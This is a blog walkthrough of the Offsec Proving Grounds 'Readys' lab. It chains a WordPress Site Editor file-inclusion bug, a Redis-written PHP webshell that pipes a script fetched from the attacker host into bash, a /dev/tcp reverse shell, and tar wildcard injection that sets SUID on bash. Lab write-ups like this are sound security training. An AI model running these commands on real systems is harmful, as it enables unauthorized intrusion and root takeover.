---
layout: post
title: "Offsec Proving Grounds - Readys Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-15
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, wordpress, lfi, site-editor, redis]
img: ":2025-12-15-readys/Pasted-image-20251215164848.png"
image_viewer_on: true
image_lazy_loader_on: true
---

IP: 192.168.120.85
Kali: 192.168.118.14

local.txt flag: 6ea05a0ec7fc7e4b288727ec9951c297
proof.txt flag:

## Vulnerabilities

| Vulnerability | Service | Impact |
|--------------|---------|--------|
| WordPress Site Editor 1.1.1 LFI (CVE-2018-7422) | HTTP port 80 | Read arbitrary files including Redis config |
| Redis unauthenticated write to writable dir | Redis port 6379 | PHP webshell → shell as alice |
| Tar wildcard injection via cron backup script | Local (cron) | SUID bash → root |

## Findings

**Attack chain:**

1. Nmap → ports 22 (SSH), 80 (HTTP/WordPress 5.7.2), 6379 (Redis)
2. WPScan → `site-editor` plugin 1.1.1 installed
3. searchsploit → CVE-2018-7422 LFI via `ajax_shortcode_pattern.php?ajax_path=`
4. LFI `/etc/redis/redis.conf` → `requirepass Ready4Redis?`
5. `redis-cli -h target -a Ready4Redis?` → authenticated
6. LFI `/etc/apache2/sites-enabled/000-default.conf` → webroot `/var/www/html` (not writable by redis)
7. LFI `/etc/systemd/system/redis.service` → `ReadWriteDirectories=-/opt/redis-files`
8. Redis CONFIG SET `/opt/redis-files` → write PHP webshell → trigger via LFI → `curl shell.sh | bash` → shell as alice
9. `cat /etc/crontab` → `*/3 * * * * root /usr/local/bin/backup.sh`
10. `backup.sh` runs `tar -cf ... *` on `/var/www/html` (owned by alice) → tar wildcard injection
11. `exploit.sh` (chmod +s /bin/bash) + `--checkpoint=1` + `--checkpoint-action=exec=bash exploit.sh` → cron fires → `/bin/bash -p` → root

---

# Recon

## Port Scan

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 7.9p1 Debian |
| 80 | HTTP | Apache 2.4.38 / WordPress 5.7.2 |
| 6379 | Redis | Redis key-value store |

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

---

## Enumeration

### WordPress — WPScan

```bash
wpscan --update --url http://192.168.120.85
```

Found plugin: `site-editor` v1.1.1 (last updated 2017).

```bash
searchsploit wordpress site editor 1.1.1
# WordPress Plugin Site Editor 1.1.1 - Local File Inclusion | php/webapps/44340.txt
```

CVE-2018-7422 — LFI via:

```
/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=<path>
```

### LFI — Redis Config

```bash
curl "http://192.168.120.85/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/etc/redis/redis.conf" -o redis.conf
grep requirepass redis.conf
# requirepass Ready4Redis?
```

### LFI — Apache Webroot

```bash
curl "...ajax_shortcode_pattern.php?ajax_path=/etc/apache2/sites-enabled/000-default.conf"
# DocumentRoot /var/www/html
```

### LFI — Redis Service Writable Dirs

```bash
curl "...ajax_shortcode_pattern.php?ajax_path=/etc/systemd/system/redis.service"
# ReadWriteDirectories=-/opt/redis-files
```

---

## Users & Credentials

| User | Password | Source |
|------|----------|--------|
| redis | `Ready4Redis?` | /etc/redis/redis.conf via LFI |

---

## Initial Foothold

### Redis CONFIG SET → PHP webshell → LFI trigger

```bash
redis-cli -h 192.168.120.85 -a Ready4Redis?
```

Write PHP webshell to Redis-writable directory:

```
config set dir /opt/redis-files
config set dbfilename test.php
set test "<?php system('curl 192.168.118.14/shell.sh | bash'); ?>"
save
```

Host the reverse shell on Kali:

```bash
# shell.sh
#!/bin/bash
/bin/bash -i >& /dev/tcp/192.168.118.14/9002 0>&1

python3 -m http.server 80
nc -lvnp 9002
```

Trigger execution via LFI:

```bash
curl "http://192.168.120.85/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/opt/redis-files/test.php"
```

Shell returned as `alice`.

---

## Privilege Escalation

### Tar Wildcard Injection via Cron — CVE: none (misconfiguration)

```bash
cat /etc/crontab
# */3 * * * * root /usr/local/bin/backup.sh

cat /usr/local/bin/backup.sh
# cd /var/www/html
# if [ $(find . -type f -mmin -3 | wc -l) -gt 0 ]; then
# tar -cf /opt/backups/website.tar *
# fi

ls -l /var/www
# drwxr-xr-x 5 alice alice 4096 ... html   ← alice owns the webroot
```

The script runs `tar *` on a directory alice controls. Tar interprets filenames beginning with `--` as flags.

```bash
cd /var/www/html
echo "chmod +s /bin/bash" > exploit.sh
touch ./"--checkpoint=1"
touch ./"--checkpoint-action=exec=bash exploit.sh"
```

Wait up to 3 minutes for cron to fire, then:

```bash
ls -l /bin/bash
# -rwsr-sr-x 1 root root ... /bin/bash

/bin/bash -p
whoami
# root
```

```bash
hostname && whoami && cat /root/proof.txt && ip a
```
